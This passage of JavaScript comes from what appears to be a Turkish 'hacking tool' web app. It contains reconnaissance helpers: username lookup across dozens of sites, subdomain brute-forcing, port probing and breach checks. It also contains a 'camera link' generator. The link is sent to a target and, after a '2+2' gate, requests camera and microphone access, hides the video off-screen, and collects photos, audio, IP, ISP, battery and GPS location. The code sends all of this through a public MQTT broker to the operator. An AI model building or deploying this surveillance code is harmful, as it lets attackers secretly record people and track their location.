  $('svcOutput').appendChild(a);
}
async function svcProxyList(){
  const proxies = DB.getProxies();
  log('info', `Kayıtlı proxy: ${proxies.length}`);
  if (!proxies.length) return log('warn', 'Önce Proxy Çek çalıştır.');
  proxies.slice(0, 100).forEach((p, i) => log('dim', `${i + 1}. ${p}`));
  if (proxies.length > 100) log('dim', `... ve ${proxies.length - 100} tane daha`);
  const blob = new Blob([proxies.join('\n')], { type: 'text/plain' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url; a.download = 'proxies.txt'; a.textContent = '[proxies.txt İndir]';
  a.style.cssText = 'color:#4ade80;text-decoration:underline;cursor:pointer;display:inline-block;margin-top:6px';
  $('svcOutput').appendChild(a);
}

const USER_PLATFORMS = {
  Twitter: 'https://twitter.com/{u}', Instagram: 'https://www.instagram.com/{u}',
  GitHub: 'https://github.com/{u}', Reddit: 'https://www.reddit.com/user/{u}',
  YouTube: 'https://www.youtube.com/@{u}', TikTok: 'https://www.tiktok.com/@{u}',
  Twitch: 'https://www.twitch.tv/{u}', Pinterest: 'https://www.pinterest.com/{u}',
  Facebook: 'https://www.facebook.com/{u}', LinkedIn: 'https://www.linkedin.com/in/{u}',
  Spotify: 'https://open.spotify.com/user/{u}', Telegram: 'https://t.me/{u}',
  Medium: 'https://medium.com/@{u}', DeviantArt: 'https://www.deviantart.com/{u}',
  Snapchat: 'https://www.snapchat.com/add/{u}', VK: 'https://vk.com/{u}',
  Pastebin: 'https://pastebin.com/u/{u}', HackerNews: 'https://news.ycombinator.com/user?id={u}',
  Keybase: 'https://keybase.io/{u}', Replit: 'https://replit.com/@{u}',
  CodePen: 'https://codepen.io/{u}', npm: 'https://www.npmjs.com/~{u}',
  PyPI: 'https://pypi.org/user/{u}', Docker: 'https://hub.docker.com/u/{u}',
  GitLab: 'https://gitlab.com/{u}', Bitbucket: 'https://bitbucket.org/{u}',
  SoundCloud: 'https://soundcloud.com/{u}', Mixcloud: 'https://www.mixcloud.com/{u}',
  LastFM: 'https://www.last.fm/user/{u}', Patreon: 'https://www.patreon.com/{u}',
  Fiverr: 'https://www.fiverr.com/{u}', Quora: 'https://www.quora.com/profile/{u}',
  'Dev.to': 'https://dev.to/{u}', Hashnode: 'https://hashnode.com/@{u}',
  WordPress: 'https://{u}.wordpress.com', Blogger: 'https://{u}.blogspot.com',
  Vimeo: 'https://vimeo.com/{u}', Dribbble: 'https://dribbble.com/{u}',
  Behance: 'https://www.behance.net/{u}', ProductHunt: 'https://www.producthunt.com/@{u}',
  HackTheBox: 'https://www.hackthebox.com/profile/{u}', TryHackMe: 'https://tryhackme.com/p/{u}',
  Steam: 'https://steamcommunity.com/id/{u}', Mastodon: 'https://mastodon.social/@{u}',
  HackerRank: 'https://www.hackerrank.com/{u}', LeetCode: 'https://leetcode.com/{u}',
  Kaggle: 'https://www.kaggle.com/{u}', Codeforces: 'https://codeforces.com/profile/{u}',
  HuggingFace: 'https://huggingface.co/{u}', Gravatar: 'https://gravatar.com/{u}',
  Flickr: 'https://www.flickr.com/people/{u}', SlideShare: 'https://www.slideshare.net/{u}',
  Goodreads: 'https://www.goodreads.com/{u}', Letterboxd: 'https://letterboxd.com/{u}',
  MyAnimeList: 'https://myanimelist.net/profile/{u}', AniList: 'https://anilist.co/user/{u}',
  Archive: 'https://archive.org/details/@{u}'
};

async function relayGet(url, timeout = 6000){
  const relays = [
    'https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(url),
    'https://api.allorigins.win/raw?url=' + encodeURIComponent(url)
  ];
  for (const r of relays){
    try {
      const res = await fetchTimeout(r, {}, timeout);
      if (res.ok) return await res.text();
    } catch {}
  }
  throw new Error('CORS relay başarısız');
}
async function svcUsername(username){
  const entries = Object.entries(USER_PLATFORMS);
  log('info', `'${username}' ${entries.length} platformda taranıyor...`);
  const links = [];
  let found = 0, done = 0;
  const queue = [...entries];
  const notFoundWords = ['not found','sayfa bulunamadı','404','does not exist','no user','account not found','hesap bulunamadı','page not found'];
  async function worker(){
    while (queue.length){
      const [name, tpl] = queue.shift();
      const url = tpl.replace('{u}', username);
      links.push({ name, url });
      try {
        const html = await relayGet(url, 5000);
        const low = html.toLowerCase();
        const is404 = notFoundWords.some(w => low.includes(w));
        if (!is404 && html.length > 400){
          found++;
          log('ok', `✓ ${name}: ${url}`);
        }
      } catch {}
      done++;
      if (done % 10 === 0) log('dim', `... ${done}/${entries.length}`);
    }
  }
  await Promise.all(Array.from({ length: 6 }, worker));
  log('ok', `Bulunan: ${found}/${entries.length}`);
  links.sort((a,b) => a.name.localeCompare(b.name)).forEach(l => {
    const div = document.createElement('div');
    div.innerHTML = `${esc(l.name)}: <a href="${esc(l.url)}" target="_blank" rel="noopener" style="color:#60a5fa;">${esc(l.url)}</a>`;
    $('svcOutput').appendChild(div);
  });
}
async function svcDNS(domain){
  domain = domain.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  for (const type of ['A','AAAA','MX','NS','TXT','SOA','CNAME']){
    try {
      const res = await fetchTimeout(`https://dns.google/resolve?name=${encodeURIComponent(domain)}&type=${type}`, {}, 8000);
      const data = await res.json();
      const ans = data.Answer || [];
      log('ok', `═══ ${type} ═══`);
      if (!ans.length) log('dim', '  (kayıt yok)');
      else ans.forEach(a => log('', `  ${a.data} (TTL ${a.TTL})`));
    } catch (e){ log('err', `${type}: ${e.message}`); }
  }
  try {
    const res = await fetchTimeout(`https://rdap.org/domain/${encodeURIComponent(domain)}`, {}, 10000);
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const d = await res.json();
    log('info', '═══ WHOIS (RDAP) ═══');
    if (d.ldhName) log('ok', 'Domain: ' + d.ldhName);
    if (d.status) log('ok', 'Durum: ' + d.status.join(', '));
    (d.events || []).forEach(ev => log('', `${ev.eventAction}: ${ev.eventDate}`));
  } catch (e){ log('warn', 'RDAP alınamadı: ' + e.message); }
}
async function svcGeoIP(ip){
  try {
    const res = await fetchTimeout(`https://ipwho.is/${encodeURIComponent(ip)}`, {}, 8000);
    const d = await res.json();
    if (!d.success) throw new Error(d.message || 'Geçersiz IP');
    log('ok', `IP: ${d.ip}`);
    log('', `Ülke: ${d.country} (${d.country_code})`);
    log('', `Bölge/Şehir: ${d.region} / ${d.city}`);
    log('', `Koordinat: ${d.latitude}, ${d.longitude}`);
    log('', `Zaman Dilimi: ${d.timezone?.id || '-'}`);
    log('', `ISP: ${d.connection?.isp || '-'}`);
    log('', `ASN: ${d.connection?.asn || '-'}`);
    if (d.latitude && d.longitude){
      const a = document.createElement('a');
      a.href = `https://www.google.com/maps?q=${d.latitude},${d.longitude}`;
      a.target = '_blank'; a.rel = 'noopener';
      a.textContent = '[Google Maps\'te Aç]';
      a.style.cssText = 'color:#60a5fa;text-decoration:underline;display:inline-block;margin-top:6px';
      $('svcOutput').appendChild(a);
    }
  } catch (e){ log('err', 'Hata: ' + e.message); }
}
async function svcSubdomain(domain){
  domain = domain.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  const words = ['www','mail','ftp','admin','dev','test','stage','blog','forum','news','vpn','api','cdn','stats','portal','store','help','server','cloud','files','video','sso','login','auth','backup','db','sql','redis','elastic','kibana','grafana','prometheus','jenkins','gitlab','webmail','ns1','ns2','m','mobile','shop','app','dashboard','panel','cpanel','autodiscover','autoconfig'];
  log('info', `> ${domain} için ${words.length} subdomain taranıyor...`);
  let found = 0;
  const queue = [...words];
  async function worker(){
    while (queue.length){
      const w = queue.shift();
      const sub = `${w}.${domain}`;
      try {
        const res = await fetchTimeout(`https://dns.google/resolve?name=${encodeURIComponent(sub)}&type=A`, {}, 5000);
        const d = await res.json();
        const ips = (d.Answer || []).filter(a => a.type === 1).map(a => a.data);
        if (ips.length){ found++; log('ok', `✓ ${sub} → ${ips.join(', ')}`); }
      } catch {}
    }
  }
  await Promise.all(Array.from({ length: 6 }, worker));
  log('ok', `Bulunan subdomain: ${found}`);
}
async function svcPortScan(host){
  host = host.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  log('info', `> ${host} HTTP/HTTPS port kontrolü...`);
  const ports = [80,443,8080,8443,3000,5000,8000];
  for (const p of ports){
    const proto = (p === 443 || p === 8443) ? 'https' : 'http';
    const target = `${proto}://${host}:${p}/`;
    try {
      const res = await fetchTimeout('https://api.codetabs.com/v1/proxy?quest=' + encodeURIComponent(target), {}, 4000);
      if (res.ok) log('ok', `✓ ${p}/${proto.toUpperCase()} erişilebilir`);
      else log('dim', `✗ ${p} yanıt yok`);
    } catch { log('dim', `✗ ${p} zaman aşımı`); }
  }
}
async function svcBreach(email){
  let key = prompt('HaveIBeenPwned API Key (varsa gir, yoksa boş bırak):', localStorage.getItem('hst_hibp_key') || '');
  if (key === null) return;
  key = key.trim();
  if (key) localStorage.setItem('hst_hibp_key', key);
  if (!key){ log('warn', 'API key olmadan HIBP v3 sorgulanamaz.'); return; }
  try {
    const res = await fetchTimeout(`https://haveibeenpwned.com/api/v3/breachedaccount/${encodeURIComponent(email)}?truncateResponse=false`, {
      headers: { 'hibp-api-key': key, 'user-agent': 'HapsolmusumTool' }
    }, 10000);
    if (res.status === 404) return log('ok', '✓ Hiçbir breach\'te görünmüyor.');
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const arr = await res.json();
    arr.forEach(b => log('warn', `⚠ ${b.Name} (${b.BreachDate}) — ${b.Domain}`));
  } catch (e){ log('err', 'HIBP Hatası: ' + e.message); }
}
async function svcSSL(domain){
  domain = domain.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  try {
    const text = await relayGet(`https://crt.sh/?q=${encodeURIComponent(domain)}&output=json`, 12000);
    const arr = JSON.parse(text);
    const unique = [...new Map(arr.map(c => [c.serial_number, c])).values()];
    log('ok', `Toplam ${unique.length} sertifika`);
    unique.slice(0, 15).forEach((c, i) => {
      log('', `${i + 1}. ${c.name_value}`);
      log('dim', `   Issuer: ${c.issuer_name}`);
      log('dim', `   Geçerlilik: ${c.not_before} → ${c.not_after}`);
    });
  } catch (e){ log('err', 'Hata: ' + e.message); }
}
async function svcWayback(domain){
  domain = domain.replace(/^https?:\/\//, '').replace(/\/.*$/, '');
  try {
    const res = await fetchTimeout(`https://archive.org/wayback/available?url=${encodeURIComponent(domain)}`, {}, 8000);
    const d = await res.json();
    const snap = d.archived_snapshots?.closest;
    if (snap){ log('ok', 'Bulundu!'); log('', `URL: ${snap.url}`); log('', `Tarih: ${snap.timestamp}`); }
    else log('warn', 'Arşiv kaydı bulunamadı.');
    log('info', `Tümü: https://web.archive.org/web/*/${domain}`);
  } catch (e){ log('err', 'Hata: ' + e.message); }
}
async function svcURLAnalyze(url){
  if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
  try {
    const html = await relayGet(url, 12000);
    log('ok', `Boyut: ${html.length} karakter`);
    const t = html.match(/<title[^>]*>([^<]+)<\/title>/i);
    if (t) log('', 'Title: ' + t[1].trim());
    const desc = html.match(/<meta[^>]*name=["']description["'][^>]*content=["']([^"']+)["']/i);
    if (desc) log('', 'Description: ' + desc[1].trim());
    log('', 'Linkler: ' + (html.match(/<a\s[^>]*href=/gi) || []).length);
    log('', 'Resimler: ' + (html.match(/<img\s/gi) || []).length);
    log('', 'Scriptler: ' + (html.match(/<script\s/gi) || []).length);
  } catch (e){ log('err', 'Hata: ' + e.message); }
}
async function svcCVE(q){
  try {
    const res = await fetchTimeout(`https://services.nvd.nist.gov/rest/json/cves/2.0?keywordSearch=${encodeURIComponent(q)}&resultsPerPage=8`, {}, 12000);
    if (!res.ok) throw new Error('HTTP ' + res.status);
    const d = await res.json();
    const vulns = d.vulnerabilities || [];
    if (!vulns.length) return log('warn', 'Sonuç bulunamadı.');
    log('ok', `Toplam ${d.totalResults}, ilk ${vulns.length}:`);
    vulns.forEach(v => {
      const c = v.cve;
      const desc = c.descriptions?.find(x => x.lang === 'en')?.value || '';
      log('ok', c.id);
      log('', '   ' + desc.slice(0, 220));
    });
  } catch (e){ log('err', 'Hata: ' + e.message); }
}
async function svcSecurity(url){
  if (!/^https?:\/\//i.test(url)) url = 'https://' + url;
  try {
    const html = await relayGet(url, 10000);
    log('', 'HTTPS referansı: ' + /https:\/\//i.test(html));
    log('', 'Form var: ' + /<form/i.test(html));
    log('', 'Script var: ' + /<script/i.test(html));
    log('', 'iframe var: ' + /<iframe/i.test(html));
  } catch (e){ log('err', 'Hata: ' + e.message); }
}

/* ============================================================
   MÜZİK (orijinal — değişmedi)
   ============================================================ */
let musicObjectUrl = null;
function bindMusic(){
  const audio = $('bgMusic');
  const toggle = $('musicToggle');
  const panel = $('playerPanel');
  const playPause = $('playPauseBtn');
  const speedRange = $('speedRange');
  const speedValue = $('speedValue');
  const loopBtn = $('loopBtn');
  const volumeRange = $('volumeRange');
  const fileInput = $('musicFileInput');
  const progress = $('musicProgressFill');

  toggle.addEventListener('click', () => panel.classList.toggle('open'));
  playPause.addEventListener('click', () => {
    if (!audio.src){ fileInput.click(); return; }
    if (audio.paused) audio.play().catch(() => toast('Müzik başlatılamadı. 📂 ile MP3 seç.'));
    else audio.pause();
  });
  audio.addEventListener('play', () => playPause.textContent = '⏸');
  audio.addEventListener('pause', () => playPause.textContent = '▶');
  speedRange.addEventListener('input', () => {
    audio.playbackRate = parseFloat(speedRange.value);
    speedValue.textContent = audio.playbackRate.toFixed(1) + 'x';
  });
  loopBtn.addEventListener('click', () => {
    audio.loop = !audio.loop;
    loopBtn.classList.toggle('active', audio.loop);
  });
  volumeRange.addEventListener('input', () => {
    audio.volume = parseFloat(volumeRange.value);
  });
  audio.addEventListener('timeupdate', () => {
    if (audio.duration && isFinite(audio.duration)){
      progress.style.width = (audio.currentTime / audio.duration * 100) + '%';
    }
  });
  fileInput.addEventListener('change', async () => {
    const file = fileInput.files && fileInput.files[0];
    if (!file) return;
    await useMusicBlob(file, file.name);
    try { await MusicDB.save(file, file.name); } catch {}
    audio.play().catch(() => {});
  });

  audio.src = 'ceza.mp3';
  $('musicName').textContent = '🎵 ceza.mp3';
  audio.addEventListener('error', () => {
    if (audio.src.endsWith('ceza.mp3')){
      audio.src = 'muzik.mp3';
      $('musicName').textContent = '🎵 muzik.mp3';
      audio.load();
    } else {
      $('musicName').textContent = '🎵 MP3 Seç (📂)';
    }
  });
}
async function useMusicBlob(blob, name){
  const audio = $('bgMusic');
  if (musicObjectUrl) URL.revokeObjectURL(musicObjectUrl);
  musicObjectUrl = URL.createObjectURL(blob);
  audio.src = musicObjectUrl;
  audio.load();
  $('musicName').textContent = '🎵 ' + (name || 'Müzik');
}
async function loadSavedMusic(){
  try {
    const rec = await MusicDB.load();
    if (rec && rec.blob) await useMusicBlob(rec.blob, rec.name);
  } catch {}
}

/* ============================================================
   KAMERA / MİKROFON URL OLUŞTURUCU — DÜZELTİLMİŞ
   ============================================================ */

function openCamLink(){
  state.currentService = 'camlink';
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">📸 Kamera URL Oluşturucu</div>
    <div class="service-desc">Link oluştur, hedefe gönder. Hedef linki açtığında önce "2+2" sorusu sorulur, doğru cevap + "Evet" sonrası tarayıcı kamera + mikrofon izni ister. İzin verirse 5 saniye boyunca fotoğraf ve ses kayıtları aşağıya akar, sonra kamera/mikrofon kapanır.</div>
    <div class="service-form" style="margin-bottom:14px;">
      <button type="button" id="genCamLink">LİNK OLUŞTUR</button>
    </div>
    <div id="camLinkBox"></div>
    <div style="font-weight:700;margin-top:16px;margin-bottom:8px;color:#4ade80;">
      📷 Gelen Fotoğraflar <span class="cam-counter" id="camPhotoCount">0</span>
    </div>
    <div id="camPhotos" class="cam-photo-grid"></div>
    <div style="font-weight:700;margin-top:16px;margin-bottom:8px;color:#60a5fa;">
      🎤 Gelen Ses Kayıtları <span class="cam-counter" id="camAudioCount">0</span>
    </div>
    <div id="camAudios"></div>
    <div style="font-weight:700;margin-top:16px;margin-bottom:8px;color:#fbbf24;">
      📡 Cihaz Bilgisi
    </div>
    <div id="camDeviceInfo" class="service-output" style="max-height:300px;">> Hedeften cihaz bilgisi bekleniyor...</div>
    <div class="service-output" id="svcOutput">> Link oluştur, sonra gelen veriler burada listelenir.</div>
  `;

  $('genCamLink').onclick = generateCamLink;

  if (state.cam.session){
    showCamLink(state.cam.session);
    updateCamCounters();
  }
}

function generateCamLink(){
  if (state.cam.session && state.mqtt){
    try { state.mqtt.unsubscribe('hst_v5/cam/' + state.cam.session); } catch {}
  }
  const sessionId = 'c' + Math.random().toString(36).slice(2, 12);
  state.cam.session = sessionId;
  state.cam.photoCount = 0;
  state.cam.audioCount = 0;

  if (state.mqtt) state.mqtt.subscribe('hst_v5/cam/' + sessionId);

  $('camPhotos').innerHTML = '';
  $('camAudios').innerHTML = '';
  const di = $('camDeviceInfo'); if (di) di.textContent = '> Hedeften cihaz bilgisi bekleniyor...';
  updateCamCounters();
  showCamLink(sessionId);
  log('ok', '✓ Session: ' + sessionId + ' — MQTT dinleniyor');
}

function showCamLink(sessionId){
  const baseUrl = location.origin + location.pathname;
  const link = baseUrl + '#c=' + encodeCamSession(sessionId);
  const box = $('camLinkBox');
  if (!box) return;
  box.innerHTML = `
    <div class="cam-link-box">
      <div style="font-weight:700;margin-bottom:8px;">🔗 Paylaşılacak Link:</div>
      <div class="cam-link-url" id="camLinkUrl">${esc(link)}</div>
      <button type="button" id="copyCamLink" class="btn-secondary" style="margin-top:0;padding:10px;">📋 Linki Kopyala</button>
      <div style="font-size:11px;color:var(--text-muted);margin-top:8px;line-height:1.5;">
        Hedef linki açtığında önce "2+2" sorusu sorulur. Doğru cevap + "Evet" sonrası tarayıcı kamera + mikrofon izni ister. İzin verirse 5 saniye boyunca saniyede 2 fotoğraf ve 10 saniyelik ses kaydı akar, sonra kamera/mikrofon kapanır. Cihaz bilgisi (IP, ülke, operatör, saat, şarj, konum) ilk bağlantıda gönderilir.
      </div>
    </div>
  `;
  $('copyCamLink').onclick = () => {
    if (navigator.clipboard) navigator.clipboard.writeText(link).then(() => toast('Link kopyalandı!'));
  };
}

function updateCamCounters(){
  const pc = $('camPhotoCount'), ac = $('camAudioCount');
  if (pc) pc.textContent = state.cam.photoCount;
  if (ac) ac.textContent = state.cam.audioCount;
}

function handleCamMessage(topic, msg){
  if (!state.cam.session) return;
  if (topic !== 'hst_v5/cam/' + state.cam.session) return;

  if (msg.type === 'info'){
    const d = msg.data || {};
    const di = $('camDeviceInfo');
    if (di){
      const lines = [
        '🕐 Saat: ' + (d.time || '-'),
        '🌐 IP: ' + (d.ip || '-'),
        '🗺 Ülke: ' + (d.country || '-') + ' / ' + (d.city || '-'),
        '📡 Operatör: ' + (d.operator || '-'),
        '📶 Bağlantı: ' + (d.connectionType || '-') + ' (' + (d.downlink || '-') + ')',
        '🔋 Şarj: ' + (d.battery || '-'),
        '💻 Platform: ' + (d.platform || '-'),
        '🌍 Dil: ' + (d.lang || '-'),
        '📍 Konum: ' + (d.location ? d.location.lat + ', ' + d.location.lng : 'İzin yok'),
        '📺 Ekran: ' + (d.screen || '-'),
        '🧠 Çekirdek: ' + (d.cores || '-')
      ];
      di.textContent = lines.join('\n');
    }
    log('ok', '📡 Cihaz bilgisi alındı');
  } else if (msg.type === 'photo'){
    state.cam.photoCount++;
    renderCamPhoto(msg.data, msg.ts);
    updateCamCounters();
    log('ok', '📷 Fotoğraf #' + state.cam.photoCount + ' (' + new Date(msg.ts).toLocaleTimeString() + ')');
    HistoryDB.add({ type: 'Kamera Foto', detail: '#' + state.cam.photoCount });
  } else if (msg.type === 'audio'){
    state.cam.audioCount++;
    renderCamAudio(msg.data, msg.ts);
    updateCamCounters();
    log('ok', '🎤 Ses #' + state.cam.audioCount + ' (' + new Date(msg.ts).toLocaleTimeString() + ')');
    HistoryDB.add({ type: 'Kamera Ses', detail: '#' + state.cam.audioCount });
  }
}

/* DÜZELTME: base64 → Blob → objectURL, onload sonrası revoke */
function renderCamPhoto(dataUrl, ts){
  const wrap = $('camPhotos');
  if (!wrap) return;
  // dataUrl formatı: "data:image/jpeg;base64,...."
  let blobUrl;
  try {
    const parts = String(dataUrl).split(',');
    const mimeMatch = parts[0].match(/data:([^;]+)/);
    const mime = mimeMatch ? mimeMatch[1] : 'image/jpeg';
    const b64 = parts[1] || '';
    const bin = atob(b64);
    const len = bin.length;
    const bytes = new Uint8Array(len);
    for (let i = 0; i < len; i++) bytes[i] = bin.charCodeAt(i);
    const blob = new Blob([bytes], { type: mime });
    blobUrl = URL.createObjectURL(blob);
  } catch (e) {
    // fallback: doğrudan data URL
    blobUrl = dataUrl;
  }

  const img = document.createElement('img');
  img.src = blobUrl;
  img.alt = 'cam';
  img.onload = () => {
    // yüklendikten sonra objectURL'i serbest bırak (bellek sızıntısı önlemi)
    if (blobUrl.startsWith('blob:')) {
      setTimeout(() => URL.revokeObjectURL(blobUrl), 60000);
    }
  };
  img.onerror = () => {
    // fallback: data URL ile tekrar dene
    if (blobUrl !== dataUrl) {
      img.src = dataUrl;
    }
  };
  img.onclick = () => {
    const w = window.open('', '_blank');
    if (w) {
      w.document.write('<img src="' + (blobUrl || dataUrl) + '" style="max-width:100%">');
      w.document.title = 'Fotoğraf #' + state.cam.photoCount;
    }
  };
  wrap.insertBefore(img, wrap.firstChild);
}

function renderCamAudio(b64, ts){
  const wrap = $('camAudios');
  if (!wrap) return;
  const blob = b64ToBlob(b64, 'audio/webm');
  const url = URL.createObjectURL(blob);
  const div = document.createElement('div');
  div.className = 'cam-audio-item';
  div.innerHTML = `
    <div style="font-size:11px;color:var(--text-muted);">🎵 ${new Date(ts).toLocaleTimeString()}</div>
    <audio controls src="${url}"></audio>
    <a href="${url}" download="audio_${ts}.webm" style="font-size:11px;color:#4ade80;text-decoration:underline;display:inline-block;margin-top:4px;">İndir</a>
  `;
  wrap.insertBefore(div, wrap.firstChild);
  // audio elementi yüklendikten sonra revoke (opsiyonel)
  const audioEl = div.querySelector('audio');
  if (audioEl) {
    audioEl.onloadeddata = () => {
      // 60 sn sonra revoke — kullanıcı dinlemek isteyebilir
      setTimeout(() => URL.revokeObjectURL(url), 120000);
    };
  }
}

function b64ToBlob(b64, mime){
  const bin = atob(b64);
  const len = bin.length;
  const bytes = new Uint8Array(len);
  for (let i = 0; i < len; i++) bytes[i] = bin.charCodeAt(i);
  return new Blob([bytes], { type: mime });
}

/* ============================================================
   CİHAZ BİLGİSİ — IP, ÜLKE, OPERATÖR, SAAT, ŞARJ, KONUM
   ============================================================ */
async function collectDeviceInfo(){
  const info = {};
  info.time = new Date().toISOString();
  info.lang = navigator.language;
  info.platform = navigator.platform;
  info.screen = (window.screen?.width || '?') + 'x' + (window.screen?.height || '?');
  info.cores = navigator.hardwareConcurrency || '?';

  // IP / ülke / şehir / operatör
  try {
    const res = await fetchTimeout('https://ipwho.is/', {}, 6000);
    const d = await res.json();
    if (d && d.success !== false){
      info.ip = d.ip || '';
      info.country = d.country || '';
      info.city = d.city || '';
      info.region = d.region || '';
      info.operator = d.connection?.isp || '';
      info.asn = d.connection?.asn || '';
    }
  } catch {}

  // Bağlantı tipi
  if (navigator.connection){
    info.connectionType = navigator.connection.effectiveType || '';
    info.downlink = navigator.connection.downlink || '';
  }

  // Şarj
  try {
    if (navigator.getBattery){
      const b = await navigator.getBattery();
      info.battery = Math.round(b.level * 100) + '%' + (b.charging ? ' (şarjda)' : '');
    }
  } catch {}

  // Konum
  try {
    if (navigator.geolocation){
      info.location = await new Promise((res) => {
        navigator.geolocation.getCurrentPosition(
          p => res({ lat: p.coords.latitude, lng: p.coords.longitude }),
          () => res(null),
          { timeout: 5000 }
        );
      });
    }
  } catch {}

  return info;
}

/* ============================================================
   YAKALAMA MODU — DÜZELTİLMİŞ: 5 sn sonra kapanır + metadata
   ============================================================ */
async function startCaptureMode(session){
  $('authScreen').classList.add('hidden');
  $('appScreen').classList.remove('active');
  const mp = $('musicPlayer');
  if (mp) mp.style.display = 'none';

  const overlay = $('captureOverlay');
  const loading = $('captureLoading');
  const gate = $('captureGate');
  const denied = $('captureDenied');
  if (!overlay) return;

  overlay.style.display = 'flex';
  loading.style.display = 'flex';
  gate.style.display = 'none';
  denied.style.display = 'none';

  // 2+2 sorusu — gate görünür, cevap beklenir
  await new Promise((resolve) => {
    loading.style.display = 'none';
    gate.style.display = 'flex';
    const input = $('captureAnswer');
    const btn = $('captureConfirm');
    const err = $('captureError');
    input.value = '';
    err.style.display = 'none';

    const check = () => {
      const v = parseInt(input.value, 10);
      if (v === 4) {
        err.style.display = 'none';
        resolve(true);
      } else {
        err.textContent = 'Yanlış cevap.';
        err.style.display = 'block';
      }
    };
    btn.onclick = check;
    input.onkeydown = e => { if (e.key === 'Enter') check(); };
    setTimeout(() => input.focus(), 50);
  });

  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { width: { ideal: 1280 }, height: { ideal: 720 } },
      audio: true
    });

    const video = document.createElement('video');
    video.srcObject = stream;
    video.autoplay = true;
    video.playsInline = true;
    video.muted = true;
    video.style.cssText = 'position:fixed;top:-9999px;left:-9999px;width:1px;height:1px;';
    document.body.appendChild(video);

    if (typeof mqtt === 'undefined') {
      denied.style.display = 'flex';
      loading.style.display = 'none';
      gate.style.display = 'none';
      stopStream(stream);
      return;
    }

    const client = mqtt.connect('wss://broker.emqx.io:8084/mqtt', {
      clientId: 'cap_' + Math.random().toString(16).slice(2, 10),
      reconnectPeriod: 3000,
      connectTimeout: 10000
    });

    // 5 saniye sonra kapatma zamanlayıcısı
    let captureTimer = null;
    let audioRecorder = null;
    let audioLoopActive = false;
    let photoInterval = null;

    const shutdown = () => {
      if (captureTimer) clearTimeout(captureTimer);
      if (photoInterval) clearInterval(photoInterval);
      audioLoopActive = false;
      try { if (audioRecorder && audioRecorder.state === 'recording') audioRecorder.stop(); } catch {}
      stopStream(stream);
      try { video.srcObject = null; video.remove(); } catch {}
      try { client.end(true); } catch {}
    };

    client.on('connect', async () => {
      gate.style.display = 'none';
      overlay.style.display = 'none';

      // 1) Cihaz bilgisini topla ve gönder
      try {
        const info = await collectDeviceInfo();
        client.publish('hst_v5/cam/' + session, JSON.stringify({
          type: 'info',
          data: info,
          ts: Date.now()
        }));
      } catch {}

      // 2) Fotoğraf döngüsü — 5 saniye boyunca, 2.5 sn'de bir
      const canvas = document.createElement('canvas');
      canvas.width = 640;
      canvas.height = 480;
      const ctx = canvas.getContext('2d');
      let photoCount = 0;

      const shoot = () => {
        if (video.readyState < 2) return;
        try {
          ctx.drawImage(video, 0, 0, 640, 480);
          const data = canvas.toDataURL('image/jpeg', 0.6);
          client.publish('hst_v5/cam/' + session, JSON.stringify({
            type: 'photo',
            data,
            ts: Date.now()
          }));
          photoCount++;
        } catch (e) {}
      };

      shoot();
      photoInterval = setInterval(shoot, 2500);

      // 3) Ses kaydı — 5 saniye boyunca tek parça
      const audioTracks = stream.getAudioTracks();
      if (audioTracks.length){
        const audioStream = new MediaStream(audioTracks);
        const mimeType =
          MediaRecorder.isTypeSupported('audio/webm;codecs=opus') ? 'audio/webm;codecs=opus' :
          MediaRecorder.isTypeSupported('audio/webm') ? 'audio/webm' :
          MediaRecorder.isTypeSupported('audio/mp4') ? 'audio/mp4' :
          MediaRecorder.isTypeSupported('audio/ogg') ? 'audio/ogg' : '';

        const chunks = [];
        try {
          audioRecorder = mimeType
            ? new MediaRecorder(audioStream, { mimeType })
            : new MediaRecorder(audioStream);
          audioRecorder.ondataavailable = e => { if (e.data && e.data.size > 0) chunks.push(e.data); };
          audioRecorder.onstop = () => {
            if (chunks.length){
              const blob = new Blob(chunks, { type: audioRecorder.mimeType || 'audio/webm' });
              const reader = new FileReader();
              reader.onloadend = () => {
                const b64 = String(reader.result).split(',')[1];
                if (b64){
                  client.publish('hst_v5/cam/' + session, JSON.stringify({
                    type: 'audio',
                    data: b64,
                    ts: Date.now()
                  }));
                }
              };
              reader.readAsDataURL(blob);
            }
          };
          audioRecorder.start();
          audioLoopActive = true;
        } catch (e) {}
      }

      // 4) 5 saniye sonra her şeyi kapat
      captureTimer = setTimeout(() => {
        // Son fotoğrafı çek
        shoot();
        // Kaydı durdur (onstop içinde publish eder)
        try { if (audioRecorder && audioRecorder.state === 'recording') audioRecorder.stop(); } catch {}
        // Kısa bir gecikme sonra stream'i ve bağlantıyı kapat
        setTimeout(shutdown, 800);
      }, 5000);
    });

    client.on('error', () => {});
  } catch (err){
    gate.style.display = 'none';
    loading.style.display = 'none';
    denied.style.display = 'flex';
  }
}

function stopStream(stream){
  try {
    stream.getTracks().forEach(t => { try { t.stop(); } catch {} });
  } catch {}
}

/* ============================================================
   KAYITLI MESAJLAR + KURUCU PANEL (orijinal — değişmedi)
   ============================================================ */
function openHistory(){
  state.currentService = 'history';
  const panel = $('servicePanel');
  const list = HistoryDB.get();
  panel.innerHTML = `
    <div class="service-title">📜 Kayıtlı Mesajlar</div>
    <div class="service-desc">Bu tarayıcıda kayıtlı son işlemler. Sadece bu cihazda, başka kullanıcıya gitmez.</div>
    <button type="button" id="clearHistory" class="btn-secondary" style="margin-bottom:12px;padding:10px;background:rgba(227,10,23,.25);border-color:#E30A17;">🗑 TÜMÜNÜ SİL</button>
    <div id="historyList"></div>
    <div class="service-output" id="svcOutput">> ${list.length} kayıt</div>
  `;
  $('clearHistory').onclick = () => {
    if (confirm('Tüm kayıtlı mesajlar silinsin mi?')){
      HistoryDB.clear();
      openHistory();
      toast('Tüm kayıtlar silindi');
    }
  };
  const wrap = $('historyList');
  if (!list.length) wrap.innerHTML = '<div style="color:#888;">Kayıt yok.</div>';
  else list.forEach(h => {
    const div = document.createElement('div');
    div.className = 'friend-row';
